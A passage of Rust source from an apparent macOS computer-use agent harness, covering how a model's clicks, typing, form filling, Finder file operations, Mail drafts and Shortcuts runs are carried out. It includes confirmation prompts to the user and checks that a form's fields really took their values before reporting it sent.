    /// what changed. `name` is the control's, for the step the user sees.
    async fn run_action(
        &mut self,
        op: &str,
        app: &str,
        name: &str,
        mut args: Map<String, Value>,
        label: Option<String>,
    ) -> Step<String> {
        if let ("type_text" | "paste", Some(text)) = (op, args.get("text").and_then(Value::as_str))
            && !self.may_type(app, &[text]).await?
        {
            return Ok("refused: the user said no".into());
        }
        let text = label.unwrap_or_else(|| format!("{op} {name}").trim_matches(space).to_owned());
        self.step(app, op, &text).await;
        // True until the read after it says otherwise.
        let changed = std::mem::replace(&mut self.changed, true);
        let key = if op == "open_app" { "bundle_id" } else { "app" };
        args.insert(key.into(), json!(app));
        let out = self.call(op, Value::Object(args)).await;
        if out.is_ok() || matches!(self.acted, Acted::Unknown) {
            self.last_app = Some(app.to_owned());
        }
        self.direct = out?["direct"] == true && op == "type_text";
        match self
            .call("feed_wait", json!({"timeout_ms": self.wait_ms}))
            .await
        {
            Err(Stop::Worker(e)) if e.code == "no_feed" => {}
            other => {
                other?;
            }
        }
        if self.skip_read {
            // What was read before the action is not the app any more.
            self.seen.remove(app);
            return Ok("ok".into());
        }
        let seen = self.read(app, "tree").await?;
        self.changed = changed || seen["diff"].as_str().is_some_and(|d| !d.is_empty());
        self.observe(app, false);
        Ok("ok".into())
    }

    /// The app's window titles: part of the app list, which takes about 0.2 s.
    async fn titles(&mut self, app: &str) -> Step<Vec<String>> {
        let apps = self.call("list_apps", json!({})).await?;
        let found = apps
            .as_array()
            .into_iter()
            .flatten()
            .find(|x| x["bundle_id"] == app);
        Ok(found
            .and_then(|x| x["windows"].as_array())
            .map(|w| w.iter().map(py_str).collect())
            .unwrap_or_default())
    }

    /// A quick sign that an open worked: the app's window titles change. A
    /// full read of a web page took 4-7 s; the model reads the app itself
    /// when it needs more than that the page is there.
    async fn opened(&mut self, app: &str, before: &[String], loading: &[&str]) -> Step<String> {
        let (until, name) = (self.desk.now() + SIGNAL_SECONDS, self.name(app));
        let loads = |title: &str| loading.contains(&title);
        let mut titles;
        loop {
            titles = self.titles(app).await?;
            if titles.is_empty() {
                // The list has only the windows on the desktop in front:
                // the app may be on another one, where its title never
                // shows here (waiting for it cost 5 s an open). The app's
                // own read tells.
                if self.look_next {
                    return Ok(format!("ok: sent to {name}; the next look shows it"));
                }
                if self.ends {
                    // Nobody uses the title, and a read of a web page took
                    // 2-6 s to tell it.
                    return Ok(format!("ok: sent to {name}"));
                }
                let title = match self.read(app, "tree").await {
                    Ok(seen) => window_title(text_of(&seen)),
                    // An app still starting may not read yet: the next
                    // round reads it.
                    Err(Stop::Worker(e)) if !fatal(&e) => String::new(),
                    Err(e) => return Err(e),
                };
                if !title.is_empty() && !loads(&title) {
                    return Ok(format!("ok: {name} now shows “{title}”"));
                }
            } else if titles != before && !loads(&titles[0]) {
                break;
            }
            if self.desk.now() >= until {
                break;
            }
            self.desk.sleep(0.3).await;
        }
        let shown: Vec<String> = titles.iter().take(3).map(|t| format!("“{t}”")).collect();
        let shown = if shown.is_empty() {
            "no window".to_owned()
        } else {
            shown.join(", ")
        };
        if titles != before {
            return Ok(format!("ok: {name} now shows {shown}"));
        }
        Ok(format!(
            "sent, but no sign yet that it opened: {name} still shows {shown}"
        ))
    }

    /// Renames, copies, reads, zips or trashes files in the home folder, as
    /// Finder (the worker never overwrites and never deletes: the Trash is
    /// a folder). Each trash asks first.
    async fn file_op(&mut self, op: &str, a: &Value, mut args: Map<String, Value>) -> Step<String> {
        let mut names = String::new();
        if op == "trash_files" || op == "zip_files" {
            let Some(files) = paths(a.get("files"), 1, 50) else {
                return Ok("bad arguments".into());
            };
            names = file_names(&files);
            args.insert("files".into(), json!(files));
        }
        let refused = self.allowed("open_app", FINDER, None, "", "").await?;
        if !refused.is_empty() {
            return Ok(refused);
        }
        if op == "trash_files"
            && self
                .ask("action", &format!("Move {names} to the Trash?"), YES_NO)
                .await?
                != "yes"
        {
            return Ok("refused: the user said no".into());
        }
        let arg = |key: &str| args.get(key).map_or("None".to_owned(), py_str);
        let label = match op {
            "rename_file" => format!("rename {} to {}", arg("path"), arg("name")),
            "read_file" => format!("read {}", arg("path")),
            "list_files" => format!("list {}", arg("path")),
            "copy_file" => format!("copy {} as {}", arg("path"), arg("name")),
            "trash_files" => format!("move {names} to the Trash"),
            _ => format!("zip {names} as {}", arg("name")),
        };
        let path = arg("path");
        self.step(FINDER, op, &label).await;
        let out = self.call(op, Value::Object(args)).await?;
        if op == "read_file" {
            // A file's text is data, like a screen.
            let text = out["text"]
                .as_str()
                .filter(|t| !t.is_empty())
                .unwrap_or("(no text)");
            self.screens.push((path, text.to_owned()));
            return Ok("ok".into());
        }
        if op == "list_files" {
            let lines: Vec<String> = (out["files"].as_array().into_iter().flatten())
                .map(|f| {
                    format!(
                        "{}  {}  {} KB",
                        py_str(&f["path"]),
                        py_str(&f["modified"]),
                        py_str(&f["kb"])
                    )
                })
                .collect();
            let text = if lines.is_empty() {
                "(empty folder)".to_owned()
            } else {
                lines.join("\n")
            };
            self.screens.push((path, text));
            return Ok("ok".into());
        }
        self.changed = true;
        Ok(match out["path"].as_str().filter(|p| !p.is_empty()) {
            Some(path) => format!("ok: {path}"),
            None => "ok".into(),
        })
    }

    /// A Mail draft with files attached, which the user sends; an address
    /// the user didn't say is left out.
    async fn mail_draft(&mut self, a: &Value) -> Step<String> {
        let field = |key: &str| match &a[key] {
            Value::String(s) => Some(s.clone()),
            Value::Null | Value::Bool(false) => Some(String::new()),
            _ => None,
        };
        let files = match a.get("attachments") {
            None | Some(Value::Null | Value::Bool(false)) => Some(Vec::new()),
            Some(Value::Array(list)) if list.is_empty() => Some(Vec::new()),
            given => paths(given, 1, 10),
        };
        let (Some(mut to), Some(subject), Some(body), Some(files)) =
            (field("to"), field("subject"), field("body"), files)
        else {
            return Ok("bad arguments".into());
        };
        self.listen();
        if !was_said(&self.said, &to) {
            to.clear();
        }
        let refused = self.allowed("open_app", MAIL, None, "", "").await?;
        if !refused.is_empty() {
            return Ok(refused);
        }
        let shown = if to.is_empty() {
            "(no address)"
        } else {
            to.as_str()
        };
        self.step(MAIL, "mail_draft", &format!("draft to {shown}: {subject}"))
            .await;
        let args = json!({"to": to, "subject": subject, "body": body, "attachments": files});
        self.call("mail_draft", args).await?;
        self.changed = true;
        self.last_app = Some(MAIL.to_owned());
        Ok("ok: the draft is open in Mail for the user to send".into())
    }

    /// Lists the user's shortcuts, or runs one: a shortcut can do anything,
    /// so each run asks first.
    async fn shortcut(
        &mut self,
        op: &str,
        a: &Value,
        mut args: Map<String, Value>,
    ) -> Step<String> {
        let refused = self.allowed("open_app", SHORTCUTS, None, "", "").await?;
        if !refused.is_empty() {
            return Ok(refused);
        }
        if op == "list_shortcuts" {
            let out = self.call(op, json!({})).await?;
            let names: Vec<String> = out["names"]
                .as_array()
                .into_iter()
                .flatten()
                .map(py_str)
                .collect();
            let text = if names.is_empty() {
                "the user has no shortcuts".to_owned()
            } else {
                names.join("\n")
            };
            self.screens.push(("shortcuts".into(), text));
            return Ok("ok".into());
        }
        let name = args
            .get("name")
            .and_then(Value::as_str)
            .unwrap_or("")
            .to_owned();
        if self
            .ask("action", &format!("Run the shortcut “{name}”?"), YES_NO)
            .await?
            != "yes"
        {
            return Ok("refused: the user said no".into());
        }
        if let Some(input) = a["input"].as_str().filter(|i| !i.is_empty()) {
            args.insert("input".into(), json!(input));
        }
        self.step(SHORTCUTS, op, &format!("run {name}")).await;
        let out = self.call(op, Value::Object(args)).await?;
        self.changed = true;
        let output = out["output"]
            .as_str()
            .filter(|o| !o.is_empty())
            .unwrap_or("(no output)");
        self.screens.push(("shortcut".into(), output.to_owned()));
        Ok("ok".into())
    }

    /// Makes a folder or moves files (the worker keeps them in the home
    /// folder, never overwriting), as Finder.
    async fn files(&mut self, op: &str, a: &Value, mut args: Map<String, Value>) -> Step<String> {
        let mut names = String::new();
        if op == "move_files" {
            let Some(files) = paths(a.get("files"), 1, 50) else {
                return Ok("bad arguments".into());
            };
            names = file_names(&files);
            args.insert("files".into(), json!(files));
        }
        let refused = self.allowed("open_app", FINDER, None, "", "").await?;
        if !refused.is_empty() {
            return Ok(refused);
        }
        let arg = |key: &str| {
            args.get(key)
                .and_then(Value::as_str)
                .unwrap_or("")
                .to_owned()
        };
        let label = if op == "move_files" {
            format!("move {names} to {}", arg("to"))
        } else {
            format!("new folder {}", arg("name"))
        };
        // Finder would move them without a question, but one action here
        // moves many files: it asks.
        if op == "move_files"
            && self
                .ask("action", &format!("Move {names} to {}?", arg("to")), YES_NO)
                .await?
                != "yes"
        {
            return Ok("refused: the user said no".into());
        }
        self.step(FINDER, op, &label).await;
        self.call(op, Value::Object(args)).await?;
        self.changed = true;
        self.last_app = Some(FINDER.to_owned());
        if self.seen.get(FINDER).is_some() {
            // What an open Finder window shows now.
            self.read(FINDER, "tree").await?;
            self.observe(FINDER, false);
        }
        Ok("ok".into())
    }

    /// Clicks the menu bar command at a["path"] (["File", "New Folder"]),
    /// checked like a click on that item.
    async fn menu(&mut self, a: &Value) -> Step<String> {
        let path: Option<Vec<&str>> = a["path"].as_array().and_then(|list| {
            let items = list
                .iter()
                .map(|x| x.as_str().filter(|s| !s.trim_matches(space).is_empty()));
            items.collect()
        });
        let Some(path) = path.filter(|p| (2..=3).contains(&p.len())) else {
            return Ok("bad arguments".into());
        };
        let Some(app) = self.resolve(a.get("app")).await? else {
            return Ok("not found".into());
        };
        let refused = self.allowed("click", &app, None, "", "").await?;
        if !refused.is_empty() {
            return Ok(refused);
        }
        let (last, parents) = path.split_last().unwrap();
        let menu = self
            .call("read", json!({"app": app, "menu_path": parents}))
            .await?;
        let Some(found) = Self::by_name(&menu, last) else {
            let items = targets(&menu)
                .into_iter()
                .filter(|(_, t)| t["role"] == "menu item");
            let names = once(
                items
                    .map(|(_, t)| name_of(t).to_owned())
                    .filter(|n| !n.is_empty()),
            );
            let said = format!(
                "no menu item {} in {}; it has: {}",
                repr(last),
                parents.join(" > "),
                names.join(", ")
            );
            return Ok(head(&said, 600));
        };
        let target = menu["targets"][&found].clone();
        let refused = self.allowed("click", &app, Some(&target), "", "").await?;
        if !refused.is_empty() {
            return Ok(refused);
        }
        let mut args = Map::new();
        args.insert("ref".into(), json!(found));
        let label = format!("menu {}", path.join(" > "));
        self.run_action("click", &app, name_of(&target), args, Some(label))
            .await
    }

    /// type_text with a ref, after an earlier action of this reply moved
    /// the focus to a text field (New Folder's name field): the model chose
    /// its ref before that field was there, so the text goes to the new
    /// focus.
    async fn at_new_focus(&mut self, mut a: Value) -> Step<(Value, bool)> {
        let Some(app) = a["app"].as_str() else {
            return Ok((a, false));
        };
        let app = self
            .names
            .get(app)
            .cloned()
            .unwrap_or_else(|| app.to_owned());
        let typing = a["op"] == "type_text" && a.get("ref").is_some() && self.changed;
        if typing
            && self
                .seen
                .get(&app)
                .is_some_and(|seen| focus_of(seen).is_none())
        {
            // A name field takes focus a moment after the action that made it.
            self.desk.sleep(FOCUS_WAIT_S).await;
            self.read(&app, "tree").await?;
        }
        let focus = self.seen.get(&app).and_then(focus_of).map(str::to_owned);
        // Only a field the model has not seen: in a web form, after typing
        // the name, "Toronto" for the next field's ref went to the name
        // field, which still had focus.
        if let Some(focus) = focus.filter(|_| typing)
            && py_str(&a["ref"]) != focus
            && self.shown_focus.get(&app).and_then(Option::as_deref) != Some(focus.as_str())
            && self
                .shown
                .get(&app)
                .is_none_or(|targets| targets.get(&focus).is_none())
        {
            a["ref"] = json!(focus);
            return Ok((a, true));
        }
        Ok((a, false))
    }

    /// Whether the action's ref still names, in the newest read, the
    /// control the model saw under it.
    fn holds(&self, a: &Value) -> bool {
        let Some(app) = a["app"].as_str() else {
            return false;
        };
        let (app, r) = (
            self.names.get(app).map_or(app, String::as_str),
            py_str(&a["ref"]),
        );
        let now = self.seen.get(app).and_then(|seen| seen["targets"].get(&r));
        now.is_some() && now == self.shown.get(app).and_then(|targets| targets.get(&r))
    }

    /// The ref of the one field whose label is `label`: the same label
    /// first, else the one label holding it or held by it ("name" for
    /// "Your name").
    fn by_label(seen: &Value, label: &str) -> Option<String> {
        // Any element flagged text-input: an <input type=email> reads as
        // role "email", a <textarea> as "text entry area".
        static INPUT: LazyLock<Regex> = LazyLock::new(|| {
            Regex::new(r"(?:^|[\s\x1c-\x1f])(\d+) [^(\n|]*\([^)\n]*text-input[^)\n]*\) ([^,\n|]+)")
                .unwrap()
        });
        let want = plain(label);
        let mut fields: HashMap<String, String> = HashMap::new();
        for (r, t) in targets(seen) {
            let role = role_of(t).to_lowercase();
            if FIELD_ROLES.iter().any(|k| role.contains(k)) && !name_of(t).is_empty() {
                fields.insert(r.to_owned(), plain(name_of(t)));
            }
        }
        for found in INPUT.captures_iter(text_of(seen)) {
            if !found[2].trim_matches(space).is_empty() {
                fields.insert(found[1].to_owned(), plain(&found[2]));
            }
        }
        let same: Vec<&String> = fields
            .iter()
            .filter(|(_, n)| **n == want)
            .map(|(r, _)| r)
            .collect();
        let near: Vec<&String> = (fields.iter())
            .filter(|(_, n)| !want.is_empty() && (n.contains(&want) || want.contains(n.as_str())))
            .map(|(r, _)| r)
            .collect();
        let hits = if same.is_empty() { near } else { same };
        match hits[..] {
            [one] => Some(one.clone()),
            _ => None,
        }
    }

    /// The ref of the one control whose name is `name` (any case), a button
    /// first; `None` when none or several.
    fn by_name(seen: &Value, name: &str) -> Option<String> {
        let want = plain(name);
        let mut hits: Vec<(&str, &Value)> = targets(seen)
            .into_iter()
            .filter(|(_, t)| plain(name_of(t)) == want)
            .collect();
        if hits.len() > 1 {
            let button =
                |t: &Value| matches!(role_of(t).to_lowercase().as_str(), "button" | "axbutton");
            if hits.iter().any(|(_, t)| button(t)) {
                hits.retain(|(_, t)| button(t));
            }
        }
        match hits[..] {
            [(one, _)] => Some(one.to_owned()),
            _ => None,
        }
    }

    /// A click on the element `r`, as the model's own action.
    async fn click(&mut self, app: &str, r: &str) -> Step<String> {
        self.act(&json!({"op": "click", "app": app, "ref": r}))
            .await
    }

    fn seen_text(&self, app: &str) -> String {
        self.seen.get(app).map(text_of).unwrap_or("").to_owned()
    }

    /// Each field set through type_text or click, with every check those
    /// take; one line per field back.
    async fn fill_form(&mut self, a: &Value) -> Step<String> {
        let submit = match a.get("submit") {
            None | Some(Value::Null) => None,
            Some(Value::String(s)) if !s.is_empty() => Some(s.as_str()),
            _ => return Ok("bad arguments".into()),
        };
        let given = a["fields"]
            .as_object()
            .filter(|f| (1..=30).contains(&f.len()));
        let fields: Option<Vec<(&str, &str)>> = given.and_then(|f| {
            // The order the model wrote them in (reply::FIELDS_ORDER).
            let order: Vec<&str> = match a[reply::FIELDS_ORDER].as_array() {
                Some(order) => order.iter().filter_map(Value::as_str).collect(),
                None => f.keys().map(String::as_str).collect(),
            };
            // Every field once: one left out would go unnoticed.
            let each: HashSet<&str> = order.iter().copied().collect();
            if each.len() != order.len() || each.len() != f.len() {
                return None;
            }
            let mut all = Vec::new();
            for label in order {
                let value = f.get(label)?.as_str()?;
                if label.is_empty() || value.chars().count() > 2000 {
                    return None;
                }
                all.push((label, value));
            }
            Some(all)
        });
        let Some(fields) = fields else {
            return Ok("bad arguments".into());
        };
        let wanted = match a.get("app") {
            Some(app) if !app.is_null() && app.as_str() != Some("") => app.clone(),
            _ => json!(SAFARI),
        };
        let Some(app) = self.resolve(Some(&wanted)).await? else {
            return Ok("not found".into());
        };
        let refused = self.allowed("read", &app, None, "", "").await?;
        if !refused.is_empty() {
            return Ok(refused);
        }
        // One question for the whole form. A menu's choice is not typed.
        let seen = self.fresh(&app).await?;
        let typed: Vec<&str> = (fields.iter())
            .filter(|(label, _)| {
                Self::by_label(&seen, label)
                    .is_some_and(|r| !role_of(&seen["targets"][&r]).contains("pop up"))
            })
            .map(|(_, value)| *value)
            .collect();
        if !self.may_type(&app, &typed).await? {
            return Ok("refused: the user said no".into());
        }
        self.agreed = typed.into_iter().map(str::to_owned).collect();
        let asked = |name: &str| fields.iter().any(|(k, _)| plain(k) == plain(name));
        let mut said: Vec<String> = Vec::new();
        // What each field that was set must still show at the end, and
        // whether it was typed into: that one's line comes from the look
        // there.
        let mut wants: Vec<(&str, Want, bool)> = Vec::new();
        // The last box typed into: a button after it sends the form.
        let mut last: Option<u64> = None;
        let mut open_before: Option<HashSet<String>> = None;
        // Fields not set as asked: the form is not sent with one of these.
        let mut unset: Vec<String> = Vec::new();
        let mut away = false;
        for &(label, value) in &fields {
            // The read after the field before this one.
            let seen = self.fresh(&app).await?;
            if self.elsewhere(&app, &seen) {
                away = true;
                break;
            }
            if open_before.is_none() {
                open_before = Some(dialogs(text_of(&seen)).into_iter().map(|d| d.0).collect());
                if let Some(window) = seen["window"].as_u64() {
                    self.window = Some((app.clone(), Some(window)));
                }
            }
            let Some(found) = Self::by_label(&seen, label) else {
                said.push(format!("{label}: no field with that label"));
                unset.push(label.to_owned());
                continue;
            };
            // A model names every field of a form, the optional ones with "".
            if value.trim_matches(space).is_empty() && holds(&found, text_of(&seen), "") {
                said.push(format!("{label}: left empty"));
                wants.push((label, Want::Text(""), false));
                continue;
            }
            let role = role_of(&seen["targets"][&found]).to_lowercase();
            if role.contains("combo box") {
                // One box that fails (stale_target, in the background)
                // leaves the other fields to fill.
                match self.suggest(&app, &found, label, value).await {
                    Ok(line) => {
                        if line.starts_with("set to ") {
                            wants.push((label, Want::Part(value), false));
                        } else {
                            unset.push(label.to_owned());
                        }
                        said.push(format!("{label}: {line}"));
                    }
                    Err(Stop::Worker(e)) => {
                        said.push(format!("{label}: {}", self.went_wrong(&e)));
                        unset.push(label.to_owned());
                    }
                    Err(e) => return Err(e),
                }
                continue;
            }
            let line = if role.contains("pop up") {
                // A menu: open it, click the option, read the value back.
                // Typed keys went to the focused text field (the Date field
                // got "window") and Return sent the form early, so no keys
                // here.
                let expanded = at_ref(&found, r" pop up button \([^)]*expanded");
                // An open menu can be a window of its own.
                let window = self.window.take();
                let mut line = String::new();
                let mut open = false;
                for _ in 0..2 {
                    line = self.click(&app, &found).await?;
                    open = !line.starts_with("ok") || expanded.is_match(&self.seen_text(&app));
                    if open {
                        break;
                    }
                }
                if !open {
                    line = "its menu did not open; nothing chosen".into();
                }
                if line.starts_with("ok") {
                    let seen = self.seen.get(&app).cloned().unwrap_or_default();
                    let items: Vec<(String, String)> = targets(&seen)
                        .into_iter()
                        .filter(|(_, t)| role_of(t).to_lowercase().contains("menu item"))
                        .map(|(r, t)| (r.to_owned(), name_of(t).to_owned()))
                        .collect();
                    let option = (items.iter().find(|(_, n)| plain(n) == plain(value)))
                        .or_else(|| items.iter().find(|(_, n)| plain(n).contains(&plain(value))))
                        .cloned();
                    if let Some((option, _)) = &option {
                        self.click(&app, option).await?;
                    }
                    let seen = self.read(&app, "tree").await?;
                    let text = text_of(&seen);
                    if expanded.is_match(text) {
                        // Closes the menu; sends nothing.
                        self.call("press_key", json!({"app": app, "key": "escape"}))
                            .await?;
                    }
                    let shows = menu_at(&found, text).unwrap_or_default();
                    line = match &option {
                        Some((_, name)) if plain(name) == plain(&shows) => {
                            wants.push((label, Want::Option(shows.clone()), false));
                            format!("set to {shows}")
                        }
                        Some(_) => {
                            let why = if self.opts.foreground {
                                ""
                            } else {
                                ": a menu choice needs Foreground input"
                            };
                            format!("not set, it shows {}{why}", repr(&shows))
                        }
                        None => {
                            let names: Vec<&str> = items.iter().map(|(_, n)| n.as_str()).collect();
                            format!("no option {}; it has: {}", repr(value), names.join(", "))
                        }
                    };
                }
                self.window = window;
                line
            } else {
                let typing = json!({"op": "type_text", "app": app, "ref": found, "text": value, "replace": true});
                let line = self.act(&typing).await?;
                if line.starts_with("ok") {
                    wants.push((label, Want::Text(value), true));
                    last = last.max(found.parse().ok());
                    if self.direct {
                        // Safari can have ignored it; what it took shows at
                        // once.
                        self.by_keys(&app, &found, value).await?;
                    }
                    continue;
                }
                line
            };
            if !line.starts_with("set to ") {
                unset.push(label.to_owned());
            }
            said.push(format!("{label}: {line}"));
        }
        if away {
            return Ok(self.left_window(&app, said, &wants));
        }
        // What each field shows now, not that it was set: a later field can
        // reset an earlier one, and a page that is built again gives its
        // refs to other boxes, so each is looked up by its label. A form is
        // not sent with one that is gone, shows something else, or can't be
        // read.
        let mut shown: Vec<(&str, bool, Option<String>, bool)> = Vec::new();
        let until = self.desk.now() + TYPED_WAIT_S;
        while !wants.is_empty() {
            // A new read after each wait below.
            let seen = self.fresh(&app).await?;
            shown = (wants.iter())
                .map(|(label, want, typed)| {
                    let (shows, set) = Self::by_label(&seen, label)
                        .map_or((None, false), |r| want.check(&r, text_of(&seen)));
                    (*label, *typed, shows, set)
                })
                .collect();
            let lost: Vec<String> = (shown.iter())
                .filter(|(_, typed, shows, set)| {
                    !set && (submit.is_some() || *typed && shows.as_deref() == Some(""))
                })
                .map(|(label, ..)| (*label).to_owned())
                .collect();
            if lost.is_empty() || self.desk.now() >= until {
                unset.extend(lost);
                break;
            }
            self.desk.sleep(0.3).await;
        }
        for (label, typed, shows, set) in &shown {
            said.push(match shows {
                _ if *set && *typed => format!("{label}: ok"),
                _ if *set => continue,
                Some(shows) if *typed => format!("{label}: typed, but it shows {}", repr(shows)),
                Some(shows) => format!(
                    "{label}: changed after it was set, it now shows {}",
                    repr(shows)
                ),
                None if submit.is_some() => {
                    let how = if *typed { "typed" } else { "set" };
                    format!("{label}: {how}, but what it shows can't be read")
                }
                None if *typed => format!("{label}: ok"),
                None => continue,
            });
        }
        // In the app the 8B sent "Where to?" alone and the search ran with
        // no dates: the boxes it left empty are named, and a done after
        // this is asked about once.
        let seen = self.fresh(&app).await?;
        if submit.is_some() && self.elsewhere(&app, &seen) {
            return Ok(self.left_window(&app, said, &[]));
        }
        let left = empty_inputs(text_of(&seen));
        self.empty = once(left)
            .into_iter()
            .filter(|n| !asked(n))
            .take(8)
            .collect();
        if !self.empty.is_empty() {
            said.push(format!("still empty: {}", self.empty.join(", ")));
        }
        match submit {
            Some(submit) if !unset.is_empty() => {
                // The site got an empty name and email: "typed, but it
                // shows ''" was reported and Send clicked all the same.
                let names = unset.join(", ");
                unset.append(&mut self.empty);
                unset.truncate(8);
                self.empty = unset;
                said.push(format!(
                    "{submit}: not clicked, the form is not sent: {names} did not take the text. Send one fill_form again; if a box stays empty, reply done and say what could not be filled in"
                ));
            }
            Some(submit) => {
                let button = self
                    .seen
                    .get(&app)
                    .and_then(|seen| Self::by_name(seen, submit));
                let mut sent = match button {
                    Some(button) => self.click(&app, &button).await?,
                    None => "no button with that name, nothing sent".into(),
                };
                // A round trip with no return date: Search opened the
                // calendar, and "Search: ok" had the 4B report the
                // calendar's prices as the flights found.
                let open_before = open_before.unwrap_or_default();
                let asks: Vec<String> = dialogs(&self.seen_text(&app))
                    .into_iter()
                    .filter(|(r, _)| !open_before.contains(r))
                    .flat_map(|(_, body)| empty_inputs(&body))
                    .filter(|n| !asked(n))
                    .collect();
                if sent.starts_with("ok") && !asks.is_empty() {
                    self.empty = once(asks).into_iter().take(8).collect();
                    sent = format!(
                        "clicked, but the form is not sent yet: it now asks for {}. If the task gives no value for it, choose an option that does not need it, or reply done and say it was not sent and what is missing",
                        self.empty.join(", ")
                    );
                }
                said.push(format!("{submit}: {sent}"));
            }
            None => {
                // The 8B left out "submit" for "then send it", read "not
                // sent" and still said the form was sent.
                let seen = self.seen.get(&app).cloned().unwrap_or_default();
                let button = targets(&seen).into_iter().find(|(r, t)| {
                    r.parse::<u64>()
                        .is_ok_and(|n| last.is_none_or(|last| n > last))
                        && matches!(role_of(t).to_lowercase().as_str(), "button" | "axbutton")
                });
                said.push(match button {
                    Some((r, t)) => {
                        format!("not sent: to send it, click {} (ref {r})", repr(name_of(t)))
                    }
                    None => "not sent: no submit button was named".into(),
                });
            }
        }
        self.observe(&app, true);
        Ok(said.join("; "))
    }

    /// Types into a box that stayed empty, by keys to the app: the engine
    /// sometimes writes a Safari box directly, which WebKit accepts and
    /// ignores. Nothing is typed unless the box has the focus and is still
    /// empty.
    async fn by_keys(&mut self, app: &str, r: &str, text: &str) -> Step<()> {
        self.keys_into(app, r, text, r#"[^\n|]*?Value: """#).await
    }

    /// Gives a box the focus and sends keys to the app, only once the box
    /// reports it (and `shows` what it must): the keys go to whatever has
    /// it. The caller reads what came of it.
    async fn keys_into(&mut self, app: &str, r: &str, text: &str, shows: &str) -> Step<()> {
        let typed = async {
            let seen = self.fresh(app).await?;
            if !shows.is_empty() && !at_ref(r, &format!(" {shows}")).is_match(text_of(&seen)) {
                // It took the text after all.
                return Ok(());
            }
            if self.focus(app, r, shows).await? {
                self.app_keys(app, text).await?;
            }
            Ok(())
        };
        match typed.await {
            Err(Stop::Worker(e)) if !fatal(&e) => Ok(()),
            other => other,
        }
    }

    /// The form's window in `app` while a form is filled there; `Some(None)`
    /// once it is gone.
    fn form_window(&self, app: &str) -> Option<Option<u64>> {
        let (of, window) = self.window.as_ref()?;
        (of == app).then_some(*window)
    }

    /// Another window of the app has the focus, or the form's is gone: keys
    /// would go there, whatever they are sent to.
    fn elsewhere(&self, app: &str, seen: &Value) -> bool {
        match self.form_window(app) {
            None => false,
            Some(None) => true,
            Some(Some(form)) => seen["active"].as_u64().is_some_and(|active| active != form),
        }
    }

    /// Keys to whatever has the focus in the form's own window: with none
    /// named they go to the window the engine dealt with last ("Toronto"
    /// went into a second Safari window).
    async fn app_keys(&mut self, app: &str, text: &str) -> Step<String> {
        let seen = self.fresh(app).await?;
        if self.elsewhere(app, &seen) {
            self.acted = Acted::No;
            return Err(Stop::Worker(WorkerError {
                code: "no_window".into(),
                detail: String::new(),
            }));
        }
        let mut args = Map::from_iter([("text".to_owned(), json!(text))]);
        if let Some(window) = self.form_window(app).flatten() {
            args.insert("window".into(), json!(window));
        }
        self.run_action("type_text", app, "", args, None).await
    }

    /// Whether the box has the focus (and `shows` what it must) after it was
    /// asked for. A click comes second: the engine refuses one while another
    /// app's window lies over the page.
    async fn focus(&mut self, app: &str, r: &str, shows: &str) -> Step<bool> {
        let refused = self.allowed("type_text", app, None, "", "").await?;
        if !refused.is_empty() {
            return Ok(false);
        }
        let focused = format!(r" [^(\n|]*\([^)\n]*reports focus[^)\n]*\){shows}");
        for click in [false, true] {
            let given = async {
                if click {
                    return Ok(self.click(app, r).await?.starts_with("ok"));
                }
                self.call("focus", json!({"app": app, "ref": r})).await?;
                self.read(app, "tree").await?;
                Ok(true)
            };
            match given.await {
                Err(Stop::Worker(e)) if !fatal(&e) => continue,
                Err(e) => return Err(e),
                Ok(false) => return Ok(false),
                Ok(true) => {}
            }
            let seen = self.fresh(app).await?;
            if at_ref(r, &focused).is_match(text_of(&seen)) {
                return Ok(true);
            }
        }
        Ok(false)
    }

    /// The line for a form whose window is no longer the one in front.
    fn left_window(
        &mut self,
        app: &str,
        mut said: Vec<String>,
        wants: &[(&str, Want, bool)],
    ) -> String {
        self.observe(app, true);
        said.extend(
            (wants.iter())
                .filter(|(.., typed)| *typed)
                .map(|(label, ..)| format!("{label}: typed")),
        );
        said.push("another window of this app came to the front, so nothing more was typed and the form is not sent. Reply done and say that the form's window has to stay in front".into());
        said.join("; ")
    }

    /// A box that suggests as you type (any site's "Where to?"): typed into
    /// by ref, Google Flights' kept nothing. Clicked, it gives the focus to
    /// its own field, takes keys there and lists choices; the first holding
    /// the value is clicked. What the box shows after.
    async fn suggest(&mut self, app: &str, r: &str, label: &str, value: &str) -> Step<String> {
        static CLICKABLE: LazyLock<Regex> = LazyLock::new(|| {
            Regex::new(r"(?m)^[\t ]*(?:[A-Z][a-z]+: )?(\d+) [^\n(]*\([^)\n]*\bclickable").unwrap()
        });
        let line = self.click(app, r).await?;
        if !line.starts_with("ok") {
            return Ok(line);
        }
        let refused = self.allowed("type_text", app, None, "", "").await?;
        if !refused.is_empty() {
            return Ok(refused);
        }
        let line = self.app_keys(app, value).await?;
        if !line.starts_with("ok") {
            return Ok(line);
        }
        self.desk.sleep(SUGGEST_WAIT_S).await;
        let seen = self.read(app, "tree").await?;
        // The list comes after the field typed into.
        let after: u64 = focus_of(&seen).unwrap_or(r).parse().unwrap_or(0);
        // Only from an open list: with none, "Economy" for a seat box
        // clicked a search result holding "economy".
        let listed =
            at_ref(&after.to_string(), r" [^\n(]*\([^)\n]*\bexpanded").is_match(text_of(&seen));
        let mut refs: Vec<u64> = (CLICKABLE.captures_iter(text_of(&seen)))
            .filter_map(|c| c[1].parse().ok())
            .collect();
        refs.sort_unstable();
        let holds = |n: &u64| {
            let name = name_of(&seen["targets"][n.to_string()]);
            *n > after && plain(name).contains(&plain(value))
        };
        let pick = refs
            .into_iter()
            .find(holds)
            .filter(|_| listed)
            .map(|n| n.to_string());
        // The list closes once it is clicked.
        let chosen = pick
            .as_ref()
            .map_or("", |p| name_of(&seen["targets"][p]))
            .to_owned();
        if let Some(pick) = &pick {
            self.click(app, pick).await?;
        }
        let seen = self.read(app, "tree").await?;
        let in_box = Self::by_label(&seen, label).unwrap_or_else(|| r.to_owned());
        let shows = value_at(&in_box, text_of(&seen)).unwrap_or_default();
        if plain(&shows).contains(&plain(value)) {
            return Ok(format!(
                "set to {}",
                if chosen.is_empty() { &shows } else { &chosen }
            ));
        }
        let why = if pick.is_some() {
            ""
        } else {
            "; no suggestion holding it was listed"
        };
        Ok(format!("typed, but it shows {}{why}", repr(&shows)))
    }

    /// "" when the action may run, else the refusal for the model. A "no"
    /// to the app ends the task. `target` is the control (none: the app
    /// itself), `title` its window's, `key` a key press.
    async fn allowed(
        &mut self,
        op: &str,
        app: &str,
        target: Option<&Value>,
        title: &str,
        key: &str,
    ) -> Step<String> {
        let (role, name) = (target.map_or("", role_of), target.map_or("", name_of));
        let target = Target {
            bundle_id: app,
            role,
            name,
